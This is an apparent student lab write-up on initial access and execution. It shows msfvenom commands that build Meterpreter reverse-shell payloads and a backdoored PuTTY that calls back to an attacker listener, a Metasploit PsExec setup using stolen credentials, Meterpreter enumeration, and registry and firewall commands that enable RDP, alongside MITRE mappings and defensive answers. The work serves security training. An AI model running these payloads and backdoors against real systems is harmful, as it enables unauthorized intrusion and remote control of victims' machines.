# Initial Access and Execution Techniques

## Overview

After completing this lab, I was able to:

- Create and embed malicious macros in Microsoft Office documents to deliver payloads.
- Backdoor legitimate Windows executables to maintain remote access.
- Use compromised credentials with Metasploit's PsExec module to establish remote access.
- Enumerate a compromised Windows host using Meterpreter and identify information that could assist with lateral movement.
- Establish access through Remote Desktop Protocol (RDP) using compromised credentials.
- Document each technique with command output, screen recordings, and explanations of its value to an attacker.

## Task 1

### Commands

```bash
# Create the RAT payload
msfvenom -p windows/meterpreter/reverse_http LHOST=10.0.17.44 LPORT=6666 -f exe > RAT.exe
```

```bash
# Start Metasploit
msfconsole -q

# Configure the listener
use exploit/multi/handler
set payload windows/meterpreter/reverse_http
set LHOST 10.0.17.44
set LPORT 6666
exploit -j
```
video:


https://github.com/user-attachments/assets/465e2cc7-3829-46d1-8477-968a5c6192b6


https://github.com/user-attachments/assets/0f11d044-8bd1-4ad9-9e27-c867dcbf1ba9



To access the shell once its connected 
```bash
sessions
sessions <current session number>
shell
```

## How This Macro Achieves Code Execution

The `AutoOpen` macro causes Microsoft Word to automatically execute the VBA code when the document is opened. Once the macro runs, it downloads `RAT.exe` from the Kali machine, saves the executable to the document directory, and then launches the file.

## MITRE ATT&CK Technique IDs

This attack uses several MITRE ATT&CK techniques:

- **T1566.001 – Phishing: Spearphishing Attachment**  
  The malicious Word document is used as the delivery method.

- **T1204.002 – User Execution: Malicious File**  
  Execution begins when the user opens the malicious document.

- **T1059.005 – Command and Scripting Interpreter: Visual Basic**  
  VBA is used to execute the macro code within Microsoft Word.

- **T1105 – Ingress Tool Transfer**  
  The macro downloads `RAT.exe` from a remote system onto the victim machine.

## Questions

### Why is the `AutoOpen` macro name significant?

`AutoOpen` is a special Microsoft Word macro name that causes the associated VBA code to run automatically when the document is opened. This removes the need for the user to manually start the macro after opening the file.

### What defensive measures can organizations implement to block macro-based attacks?

Organizations can use Group Policy to restrict or disable macros across Microsoft Office applications. Macros should only be allowed when they are specifically required, and organizations can further reduce risk by permitting only trusted or digitally signed macros.


# Task 2 – Backdooring a Legitimate Executable

## Commands Used

```bash
# Download the legitimate PuTTY executable
wget http://the.earth.li/~sgtatham/putty/latest/x86/putty.exe
```

```bash
# Create a modified PuTTY executable containing the Meterpreter payload
msfvenom -a x86 --platform windows -x putty.exe -k \
-p windows/meterpreter/reverse_tcp \
LHOST=10.0.17.44 LPORT=6666 \
-e x86/shikata_ga_nai \
-f exe -o backdoor-putty.exe
```

```bash
# Start Metasploit
msfconsole -q

# Configure the listener
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.0.17.44
set LPORT 6666
exploit -j
```

## Video

https://github.com/user-attachments/assets/5446324a-c403-4943-af5b-579a7013b264



## How This Technique Achieves Persistence and Evasion

This technique does **not provide persistence by itself**. If the victim closes the malicious process or restarts the computer, the Meterpreter session will normally be lost. Additional persistence mechanisms, such as a startup entry, scheduled task, service, or another automatic execution method, would be required to reconnect after a reboot.

The primary evasion technique demonstrated here is hiding a malicious payload inside an otherwise legitimate executable. Because the modified program is based on PuTTY and may still appear or behave similarly to the legitimate application, a user may be less suspicious of it.

Encoding or modifying the payload can also change its byte pattern, which may interfere with simple signature-based detection. However, this does **not guarantee that modern antivirus or EDR software will fail to detect it**, since modern security products also analyze behavior, reputation, signatures, and other indicators.

## MITRE ATT&CK Technique IDs

- **T1027 – Obfuscated Files or Information**  
  Payload encoding or modification can make the malicious content more difficult to identify using simple static signatures.

- **T1027.009 – Embedded Payloads**  
  The Meterpreter payload is embedded inside an otherwise legitimate executable. :chatgpt-content-reference{index="1"}

- **T1204.002 – User Execution: Malicious File**  
  The user must execute the modified executable for the malicious payload to run. :chatgpt-content-reference{index="2"}

- **T1036.005 – Masquerading: Match Legitimate Resource Name or Location**  
  Presenting the modified executable as PuTTY can make it appear to be legitimate software. :chatgpt-content-reference{index="3"}

## Questions

### Why can backdoored executables be difficult for antivirus software to detect?

A backdoored executable may retain much of the legitimate program's original structure and functionality while containing additional malicious code. Modifying or encoding the payload can also change its static signature.

However, antivirus software does not rely only on lists of known malicious files. Modern antivirus and EDR products can also detect suspicious behavior, unusual network connections, modified executables, reputation problems, and other indicators. Because of this, backdooring a legitimate executable does not guarantee successful evasion.

### How could an attacker distribute a backdoored executable at scale?

An attacker could disguise the modified executable as legitimate software and distribute it through methods such as malicious download sites, phishing messages, compromised websites, or tampered software packages. The goal would be to convince users that they are installing a legitimate application when they are actually executing a modified version.

### What is the risk of using unsigned or unverified software from third-party sources?

Software obtained from untrusted or unverified sources may have been modified to contain malware, including trojans, credential stealers, ransomware, or remote-access tools. Running compromised software could result in unauthorized access, data theft, malware spreading across the network, or additional systems being compromised.

Verifying digital signatures, hashes, and the software's original download source helps reduce this risk.


# Task 3 – PsExec Access and Host Enumeration

## Commands

```bash
# Configure PsExec
msfconsole -q

use exploit/windows/smb/psexec
set RHOST 10.0.17.62
set SMBUser champuser
set SMBPASS <redacted>
set PAYLOAD windows/x64/meterpreter/reverse_https
set LHOST 10.0.17.44
set LPORT 6666

# Only if required by the target
set SMB::ProtocolVersion 2

run
```

```bash
# Configure screen sharing from the Meterpreter session

sessions <session_id>

# View running processes and locate explorer.exe
ps

# Migrate into the desired process
migrate <pid>

# Background the Meterpreter session
background

use post/multi/manage/screenshare
set SESSION <session_id>
run
```

## Enumeration Commands

### `ipconfig`

**Type:** Windows shell command

**What it reveals:**

`ipconfig` displays the system's network configuration, including local IP addresses, subnet masks, default gateways, and other adapter information. This helps an attacker understand where the compromised machine sits on the network and what other networks may be reachable.

**MITRE ATT&CK:**  
**T1016 – System Network Configuration Discovery**

---

### `sysinfo`

**Type:** Meterpreter built-in command

**What it reveals:**

`sysinfo` provides basic information about the compromised system, such as the operating system, architecture, hostname, and system environment. This can help determine which payloads or follow-on techniques are compatible with the host.

**MITRE ATT&CK:**  
**T1082 – System Information Discovery**

---

### `ps`

**Type:** Meterpreter built-in command

**What it reveals:**

`ps` lists the processes currently running on the compromised system. Depending on available information, it can also help identify process owners, security software, user applications, and possible processes that could be targeted for migration.

**MITRE ATT&CK:**  
**T1057 – Process Discovery**

---

### `netstat -an`

**Type:** Windows shell command

**What it reveals:**

`netstat -an` displays active network connections and listening ports using numerical IP addresses and port numbers. This can reveal services running on the host, current communications, and other systems the machine is interacting with.

**MITRE ATT&CK:**  
**T1049 – System Network Connections Discovery**

---

### `getuid`

**Type:** Meterpreter built-in command

**What it reveals:**

`getuid` identifies the account context under which the Meterpreter session is currently running. This allows the attacker to determine whether the session is running as a normal user, administrator, or a highly privileged account such as `NT AUTHORITY\SYSTEM`.

**MITRE ATT&CK:**  
**T1033 – System Owner/User Discovery**

---

### `getprivs`

**Type:** Meterpreter built-in command

**What it reveals:**

`getprivs` displays the Windows privileges assigned to the current access token. This can show whether the current session possesses elevated privileges that could be useful for additional actions.

**MITRE ATT&CK:**

There is not a direct ATT&CK Discovery technique specifically for simply listing token privileges. **T1134 – Access Token Manipulation** would only apply if the token or its privileges were actually manipulated or abused, so `getprivs` itself should not be labeled as T1134.

---

### `systeminfo`

**Type:** Windows shell command

**What it reveals:**

`systeminfo` provides detailed operating system information, including the Windows version and build, architecture, installed hotfixes, boot time, and other system details. An attacker could use this information to identify the host configuration and determine whether known vulnerabilities or missing patches may be relevant.

**MITRE ATT&CK:**  
**T1082 – System Information Discovery**

---

### `arp -a`

**Type:** Windows shell command

**What it reveals:**

`arp -a` displays the host's ARP cache, which maps recently resolved local-network IP addresses to MAC addresses. This can provide clues about other systems the compromised host has communicated with or discovered on the local network.

**MITRE ATT&CK:**

- **T1016 – System Network Configuration Discovery**
- **T1018 – Remote System Discovery**

---

### `net localgroup administrators`

**Type:** Windows shell command

**What it reveals:**

`net localgroup administrators` lists the users and groups that belong to the local Administrators group. This identifies accounts that have elevated privileges on the machine and may reveal local or domain accounts that are useful for follow-on activity.

**MITRE ATT&CK:**  
**T1069.001 – Permission Groups Discovery: Local Groups**

---

## Video

https://drive.google.com/file/d/1X9uG1baI2kGQrTvwNv-J8Xe1M-UpJfxV/view?usp=drive_link


## Questions

### Why would you use `reverse_https` instead of `reverse_tcp`?

`reverse_https` carries the Meterpreter connection over HTTPS rather than using a raw TCP connection. This provides an encrypted transport and can make the traffic resemble normal HTTPS communication more closely.

It may also work better in environments where outbound web traffic is allowed while arbitrary TCP connections are restricted. However, using HTTPS does **not automatically bypass firewalls, proxies, IDS, or EDR systems**.

### Why is using a non-default port important for operational security?

Using a non-default port can make a service less obvious to very basic scans or tools that check only common ports. However, changing a port does not actually hide the service from a thorough port scan or modern network monitoring.

For the Meterpreter connection in this lab, using port `6666` simply changes the network endpoint used for the connection; it should not be treated as a major security or evasion mechanism by itself.

### Which of the 9 enumeration commands revealed the most valuable information for lateral movement and why?

`net localgroup administrators` provided particularly useful information because it identifies accounts and groups with local administrator privileges on the compromised host.

If a domain account appears in the local Administrators group, that information could help identify an account that may also have privileged access to other systems. However, the command alone does not prove that the same account has access elsewhere on the network.

### How does the `getuid` output confirm the stolen credential attack was successful?

`getuid` shows the security context of the Meterpreter session after PsExec successfully establishes access.

If the session is running as `NT AUTHORITY\SYSTEM`, it confirms that the PsExec execution resulted in a highly privileged session on the target. It does **not necessarily mean that the stolen account itself was `SYSTEM`**. Instead, valid privileged credentials were used to authenticate to the target, and PsExec then created a service that executed the payload with SYSTEM privileges.

# Task 4 RDP as Initial Access

## Objective

The goal of this lab was to enable Remote Desktop Protocol (RDP) on a Windows 10 target and establish a graphical remote session using compromised credentials.

**MITRE ATT&CK:**  
- T1021.001 – Remote Services: Remote Desktop Protocol  
- T1078 – Valid Accounts  

---

## Enabling RDP

RDP was enabled on the Windows 10 VM and the Windows firewall was configured to allow Remote Desktop traffic.

```cmd
REG ADD "HKLM\System\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="remote desktop" new enable=yes
```

RDP was then verified as listening on TCP port **3389**.

```cmd
netstat -an | findstr 3389
```

---

## Connecting with RDP

From the attack VM, `xfreerdp3` was used to establish an RDP session with the Windows 10 system using the compromised account credentials.

```bash
xfreerdp3 /u:champuser /p:<PASSWORD> /v:<WINDOWS_10_IP> /cert:ignore
```

https://github.com/user-attachments/assets/0964653e-cf04-4fa1-8c13-019442ab61d0



---



## How an Attacker Uses RDP

If RDP is exposed or an attacker gains access to valid credentials, RDP can provide direct graphical access to a Windows system. Once inside the network, compromised credentials can also potentially be used to access additional systems.

Unlike Meterpreter, which primarily provides a command-based post-exploitation interface, RDP gives the attacker a full graphical Windows desktop.

---

## Questions

### How does an RDP session differ from a Meterpreter session?

RDP provides a visual graphical desktop, while Meterpreter provides a command-driven post-exploitation interface with specialized tools and capabilities.

### Why is RDP useful for interacting with a graphical environment?

RDP is built into Windows and allows remote interaction with the normal Windows desktop without requiring an additional graphical remote-access program.

### What indicators could suggest unauthorized RDP access?

Possible indicators include:

- Unexpected traffic on TCP port 3389
- Connections from unfamiliar IP addresses or locations
- Large numbers of failed login attempts
- Successful logins following repeated failures
- RDP activity occurring at unusual times

### How can organizations reduce the RDP attack surface?

Organizations can reduce risk by avoiding direct exposure of port 3389 to the internet, requiring secure remote-access methods such as VPN or Zero Trust access, limiting which accounts can use RDP, and segmenting networks to restrict unnecessary access.

---

## Takeaway

This lab demonstrated how valid credentials combined with RDP can provide an attacker with full graphical access to a Windows system. It also showed why exposed RDP services and compromised credentials represent a significant security risk.